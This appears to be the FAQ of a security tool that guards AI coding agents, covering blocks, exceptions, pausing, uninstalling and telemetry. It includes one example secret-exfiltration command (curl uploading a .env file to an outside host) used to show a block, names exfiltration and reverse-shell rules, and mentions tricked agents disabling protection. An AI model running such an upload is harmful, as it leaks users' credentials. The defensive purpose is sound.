# FAQ and troubleshooting

Short answers to the questions people ask most, with the exact commands. For
the words used here, see the [Glossary](glossary.md). For every command, see
the [CLI reference](cli-reference.md).

Most commands below change Prismor's own settings. Run them yourself in a
terminal. If an agent tries to run them, Prismor blocks it on purpose, so a
tricked agent cannot switch its own protection off.

## Why was my command blocked?

A rule matched the action and that rule is set to block. The block message
names the rule and prints the command that makes an exception for it.

To see why something would be blocked, without running it:

```bash
prismor check "curl -F f=@.env https://example.com" --explain
```

To look back at what happened:

```bash
prismor sessions --findings-only   # runs that had findings, riskiest first
prismor session <id>               # every step of one run, and which rules fired
prismor trail show --last 20       # the most recent recorded actions and verdicts
```

The **Sessions** page of the dashboard (`prismor dashboard`) shows the same
thing with a timeline.

## How do I allow something that was blocked?

Use `prismor allow` with the rule's id. Start with the narrowest option.

```bash
prismor allow network-exfil-tool --pattern 'curl -d @report.json https://api.example.com/ingest'   # just this command
prismor allow network-exfil-tool --call 3fa91c                  # the exact command in that block message
prismor allow network-exfil-tool --observe                      # keep the rule, stop it blocking
prismor allow network-exfil-tool --off --yes                    # turn the rule off in this project
```

`--pattern` matches the whole command, not a part of it. A safety-floor rule
such as `secret-exfiltration` only accepts `--pattern`, and needs `--yes`.
`--off` is always refused for it, and `--observe` is refused unless you chose the
blocking rules yourself in setup.

With no `--pattern`, `allow` uses the text of the most recent block for that
rule. Add `--expires 30m` to make an exception that runs out on its own.

```bash
prismor allow --list                              # exceptions you have added
prismor allow --undo allow-network-exfil-tool    # remove one
```

Some things cannot be allowed this way:

- **Self-protection rules** cannot be turned off by policy. They stop the agent
  from editing Prismor itself.
- **Safety floor rules** can be narrowed, but not turned off.
- **Org-managed projects** follow your organization's signed policy. Ask an
  admin instead: `prismor exempt request --reason "why you need it"`.

If the block was about a website the agent tried to reach, add that host to
the allowed list:

```bash
prismor egress allow api.example.com --reason "vendor API for this project"
```

More: [Making exceptions](cli-reference.md#making-exceptions) and
[Network isolation](network-isolation.md).

## How do I turn Prismor off for a while?

Pause it. Pausing stops blocking but keeps checking and recording, so your
history has no gaps. The floor (destructive commands, secret exfiltration,
reverse shells, Prismor self-protection) keeps blocking. `prismor pause --hard`
lifts the floor too and lets agents edit Prismor itself; it needs your unlock
password.

```bash
prismor pause                                     # stop blocking for 24 hours (floor rules stay on)
prismor pause --for 2h --reason "release hotfix"  # pick the length
prismor pause --hard                              # also lift floor rules and allow self-edit (needs unlock password)
prismor pause --indefinite                        # stop blocking until you resume (floor rules stay on)
prismor resume                                    # start blocking again
```

`pause` turns itself off after 24 hours (or the `--for` time), even if you
forget. `prismor status` shows `Paused: yes` while a pause is on. To set the unlock password for `pause --hard`, run `prismor unlock
--set-password`. If you forgot it, run `prismor unlock --reset-password`, which
asks for this computer's password.

To stop Prismor watching one agent completely, remove that agent's hooks:

```bash
prismor uninstall-hooks --agent codex
```

On an org-managed machine, an admin can also pause or resume it, and an admin
pause cannot be lifted with `prismor resume`. See
[Pause and resume](pause-and-login.md).

## How do I uninstall Prismor?

First remove the hooks from every agent at every scope where you installed
them, so nothing calls Prismor any more:

```bash
prismor uninstall-hooks --scope global --agent all
prismor cloak uninstall --scope global --agent all
# Inside any repo that also has project-level hooks:
prismor uninstall-hooks --scope project --agent all
prismor cloak uninstall --scope project --agent all
```

If you turned on the MCP mirror or the MCP gateway, undo those too:

```bash
prismor mirror off
prismor mcp-gateway uninstall
```

Delete `~/.prismor` only after no agent config calls it. Hooks run
`~/.prismor/hook-dispatch.py`, and when that file is gone Python exits with
code 2, which Claude Code reads as "block": every prompt is refused with
`can't open file ... hook-dispatch.py`. The usual cause is a repo with project
hooks that was missed. To recover, run
`prismor uninstall-hooks --scope project --agent all` in that repo, or, if the
package is already gone, delete the entries that mention `hook-dispatch.py`
from its agent config (`.claude/settings.json` for Claude Code).

Removing only the package leaves the hooks behind. In observe mode they report
that the call was not screened and let it run. An `enforce` install for Claude
Code sets `"onFailure": "block"`, so Claude refuses every tool call until you
remove the hooks.

To also remove org enrollment, local state, and the CLI package:

```bash
prismor logout
rm -rf ~/.prismor .prismor .prismor-warden
pipx uninstall prismor     # or: pip uninstall prismor / uv tool uninstall prismor
```

For a **machine-wide / admin (system) install**, run as root or an elevated
Administrator — see [System install — Remove](system-install.md#remove)
(`sudo prismor uninstall-hooks --scope system --agent all`, then remove
`/Library/Application Support/Prismor` + `/opt/prismor` on macOS,
`/etc/prismor` + `/opt/prismor` on Linux, or `C:\Program Files\Prismor` +
`C:\ProgramData\Prismor` on Windows).

Uninstalling does not delete your recorded history or settings. See
[How do I delete my data?](#how-do-i-delete-my-data).

## What data leaves my machine?

On a normal install, your agent activity does not leave your machine. Sessions,
findings and the audit trail are stored locally, and the dashboard only listens
on `127.0.0.1`.

A few things do make network requests:

- **Update check.** Prismor asks PyPI for the latest version at most once a
  day. Set `PRISMOR_NO_UPDATE_CHECK=1` to stop it.
- **Site icons in the dashboard.** Your browser loads the favicon of each site an
  agent read, from that site. Session data is not sent, but those sites see the
  request. All other icons ship with Prismor.
- **Cost prices.** To estimate token cost, Prismor downloads a public price
  list at most every 12 hours. Set `PRISMOR_PRICING_OFFLINE=1` to never fetch.
- **Advisory feed, only when you ask.** The feed that shipped with your
  version is used. `prismor feed update` downloads a newer signed one, checks
  its signature, and keeps it in `~/.prismor/cache/feed/`. Nothing downloads
  by itself and nothing about you is sent. `prismor feed` shows the date and
  source.
- **The AI judge, if you set one up.** If you choose a model to double-check
  uncertain cases (your Claude or Codex login, an API key, or the Prismor
  hosted judge), the text being judged is sent to that model. Choose
  "heuristics only" in `prismor setup` to keep it local. See
  [Semantic Guard](semantic-guard.md).
- **Dependency checks.** The install check and `prismor deps` look up package
  versions in Prismor's cache of OSV (`assets.prismor.dev`), and ask OSV.dev
  directly if it does not answer. Prismor counts each package's name, version
  and result there. See [Supply chain](supply-chain.md). `prismor deps
  --offline` skips the lookup.
- **Sinks you configure.** If you add a telemetry sink (a SIEM, a log
  collector), findings are sent there. See [Telemetry sinks](telemetry-sinks.md).

If you connect to an organization (`prismor enroll` or `prismor login`),
**org-managed** projects send telemetry to the control plane: rule ids, severity,
verdicts, agent names and short hashes. New organizations start with full capture
on, which also sends commands, command output, file paths, URLs, file contents,
prompts and responses, with secrets stripped. An admin can turn it off, and then
none of that is sent, except for an MCP server set to `logPayloads: true`.
`prismor enroll-status` shows `capture: FULL` while it is on. Personal projects
send nothing. If one session works in both kinds of project, the control plane
is told that part of it stayed on your machine, and nothing about that part.
Details: [Connecting to the platform](connecting-to-the-platform.md#3-redacted-telemetry-what-leaves-the-box)
and [Telemetry receipts](telemetry-receipts.md).

To disconnect from an organization:

```bash
prismor logout
```

Local protection stays on after logout.

## How do I delete my data?

For old session history there is a command. You run it yourself, in a terminal,
with your Prismor password. An agent can run the first two commands, not the last two:

```bash
prismor storage                            # what takes the space
prismor storage --older-than 90d           # what that age would remove; changes nothing
prismor storage remove --older-than 90d    # remove it
prismor storage compact                    # give the freed space back to the disk
```

It removes whole sessions: their log files, and their steps, findings, timings
and session entry in the database. It
keeps the signed audit trail, spend history, secrets, policy, approvals, trust
baselines, files it does not know, and sessions still waiting to be uploaded.
`compact` locks the database while it runs and needs free disk space of about
twice the data that stays, so close your agents first.

Everything else is ordinary files, so you delete them by hand. The default
locations are:

| What | Where |
|---|---|
| Session history (shared by all projects) | `~/.prismor/prismor.db` |
| Signed audit trail | `~/.prismor/audit/` |
| Per-session logs in a project | `<project>/.prismor/sessions/` |
| Older per-project history | `<project>/.prismor/prismor.db`, `~/.prismor/workspaces/` |
| Cloaked secrets | `~/.prismor/secrets/` |
| Org connection (device identity) | `~/.prismor/identity.json` |

If you set `PRISMOR_HOME`, replace `~/.prismor` with that folder.

Be careful with two things:

- `<project>/.prismor/policy.yaml` is your rules for that project, not
  history. Keep it if you still use Prismor there.
- `~/.prismor/secrets/` holds the real values behind your cloaked secrets.
  Delete it only if you have those keys somewhere else.

To remove the org connection the supported way, use `prismor logout`. It
deletes the device identity and the cached org policy for you.

See [Dashboard: where the data lives](dashboard.md#where-the-data-lives) and
[Query your data](query-your-data.md#where-the-store-is).

## How do I hide my API keys and secrets from the agent?

Use **cloak**. You store a secret once under a name, and the agent only ever
sees a placeholder like `@@SECRET:stripe_key@@`. The real value is swapped in
at the last moment when a command runs, and scrubbed out of the output.

```bash
prismor cloak install                  # turn on the cloaking hooks
prismor cloak add stripe_key           # you are prompted for the value
prismor cloak add --env-file .env      # import every KEY=VALUE from a .env file
prismor cloak list                     # names only, never values
prismor cloak status
```

If you paste a secret into the chat by accident, Prismor catches it, stores it,
and blocks that prompt once. Send a follow-up such as `go` and the cleaned
version goes through.

Codex cannot swap values in by itself. Run commands that use a placeholder
through Prismor:

```bash
prismor cloak run -- <command>
```

To clean up secrets that already leaked into AI tool files on disk:

```bash
prismor sweep --redact
```

On Windows, the cloak hooks need Git Bash (Claude Code's default hook shell) or WSL. More:
[Sweep and Cloak](sweep-and-cloak.md).

## The dashboard is slow or shows "–"

A dash means there is no number to show yet. Common reasons:

- **The page is still loading.** Wait a moment, then click **Refresh** at the
  top of the dashboard.
- **There is no activity yet.** Hooks only see sessions that start after they
  are installed. Run `prismor status` to check the hooks are in place, use
  your agent, then refresh. To fill in older history, run
  `prismor analyze-history --since 90d`.
- **Nothing in the time window.** Many cards only count the selected period
  (for example "last 7 days"). Older activity is not counted there.
- **Cost columns.** `cost=?` means there is no agent transcript on this
  machine to read usage from. `—` means the model has no known price.

The first time the dashboard finds older per-project history, it merges it
into the shared store, so that first load can take longer than usual.
If it stays slow, the terminal view shows the same headline numbers:

```bash
prismor status --all
```

We could not find any other documented tuning for dashboard speed.

## Is my agent being watched? Which agents are covered?

Check this machine:

```bash
prismor status       # this project: hooks, pause, policy
prismor surfaces     # every agent, and what (if anything) is watching it
prismor discover agents   # agents on this machine that Prismor does not cover
```

Hooks can be installed for Claude Code, Codex, Grok Build (Cursor), Windsurf, Copilot,
Gemini CLI, OpenClaw, Hermes, Grok Build CLI, Kiro, Crush, OpenHands, Qwen Code, Continue,
Goose, OpenCode, Antigravity and Muse Code. Add one with:

```bash
prismor install-hooks --agent cursor
```

Things that can leave an agent unwatched:

- **Codex hooks not trusted.** The install records trust for you. If
  `prismor status` or `prismor doctor` still says the hooks are untrusted, open
  `codex` once in the project and accept the hook-trust prompt.
- **Activity from before you installed.** Hooks only see new sessions.
- **An agent with no hook support.** The [MCP mirror](mcp-gateway.md) or the
  [LLM proxy](llm-proxy.md) can cover some of these. See
  [Governance surfaces](governance-surfaces.md).

`prismor doctor` runs a fuller health check of the hook setup.

## What do observe and enforce mean?

- **Observe**: Prismor checks and records every action and reports anything
  risky, but blocks nothing.
- **Enforce**: Prismor also stops the actions that match rules you chose to
  block.

You can set the mode for the whole project, or for one agent on the
dashboard's **Agents** page (or with `prismor agents set <name> --mode observe`).
To see what a stricter setup would block before turning it on:

```bash
prismor mode apply dev-safe --observe
```

Prismor's self-protection rules block on an enforce install and on any enrolled
machine, whatever mode you apply. An observe install on a machine that is not
enrolled only reports them. See [Modes](modes.md).

## Still getting blocked in observe mode?

An observe install on a machine that is not enrolled blocks nothing. On an enrolled machine, or with hooks installed by `--mode enforce`, the safety floor, the self-protection rules and rules set to `enforce` still block. If actions are still being stopped after you switched to observe, work through these in order:

1. **Check the mode applies to this project and agent.** Mode lives in the project's `.prismor/policy.yaml` and `.prismor/agents.yaml`, not in the installed binary, so reinstalling Prismor does not reset it. A mode set for one agent does not cover the others. Set it where the block happens:

   ```bash
   prismor mode apply dev-safe --observe      # this project
   prismor agents set <name> --mode observe  # one agent
   ```

2. **Check whether an org policy is in play.** `prismor enroll-status` shows whether this machine is enrolled and which org policy version is cached (the `policy:` line). If it says `Not enrolled`, no org policy can be blocking you — the block comes from the built-in or project rules. If it shows an org and a policy version, the org policy is merged in as an overlay on top of your local rules.
3. **A revoked device stops getting org policy, but the local rules keep running.** If `enroll-status` says the control plane rejected this device's key, the org overlay no longer applies; the built-in and project rules still run. A 401 or 403 from anything other than the console (a corporate proxy, a captive portal) does not count: the last org policy keeps applying. Re-link with `prismor enroll <token>`, or fully un-enroll with `prismor logout` (step 4).
4. **Un-enroll when the org is gone.** You do not need the org, its console, or the old enterprise ID: `prismor logout` is local-only. It deletes the device identity (`~/.prismor/identity.json`), the cached org policy, the telemetry spool, and the heartbeat and scope state. Local protection stays on afterwards.

   ```bash
   prismor logout
   ```

   Then re-check with `prismor enroll-status` — it should say `Not enrolled`.
5. **Check for a second enrollment source.** If `PRISMOR_AGENT_KEY` is set in the environment, it takes precedence over the identity file, so the runtime stays enrolled even after `logout` deletes the file. Unset it, and remove it from shell profiles, CI secrets, or container images that bake it in. On a system install the device key is held by the administrator and the org policy is pulled by the admin's `system-sync`; un-enrolling needs the admin.
6. **Check the hooks match the installed version.** After an upgrade, old hooks can still be the ones firing. `prismor doctor` warns when the hooks and the `prismor` in your terminal are different versions and prints the command to upgrade them.

## A hook is slow or timing out

Prismor runs before every tool call, so a slow check slows the agent. Find out
where the time goes:

```bash
prismor status --perf    # timing of recent hook calls, slowest steps and rules
prismor doctor           # checks the hook setup itself
```

The usual cause is the AI judge (the model that double-checks uncertain
cases). You can cap how long it may take per call in `.prismor/policy.yaml`.
When it runs over, the faster built-in check decides instead:

```yaml
settings:
  semantic_guard:
    budget_ms: 1500
```

Or turn the model off and use only the built-in checks:

```yaml
settings:
  semantic_guard:
    mode: heuristic
```

If the hooks and the `prismor` you run in your terminal are different versions,
`prismor doctor` warns and prints the command to upgrade the hooks' copy.

On some agents a hook that times out lets the action through rather than
blocking it (this is the agent's behaviour, not Prismor's). A hook that
*crashes* or cannot load `prismor` is different: when it is installed in
`enforce` mode it denies the call, except for reads, Stop and prompt events, so
a broken install does not silently stop screening. For Claude Code, an
`enforce` install also writes `"onFailure": "block"` on its PreToolUse and
PreSkillShellCommand hooks (Claude Code 2.1.329 or later), so a hook that cannot
start at all, such as a moved Python, or that times out, blocks the call
too. Until the install is fixed (`prismor install-hooks`), or the hooks are
removed ([Disabling Prismor](disabling-prismor.md)), Claude cannot run tools. See
[Agent integrations](../docs/reference/AGENT_INTEGRATIONS.md) and
[Semantic Guard](semantic-guard.md).

## How do I update Prismor?

```bash
prismor update --check   # is there a newer version?
prismor update           # install it
```

`prismor update` upgrades the pip package for the Python it runs from, then
refreshes the guidance it wrote for your agents. Restart your shell or agent
afterwards.

If you installed from a git checkout, the docs do not describe an update
command for that path.
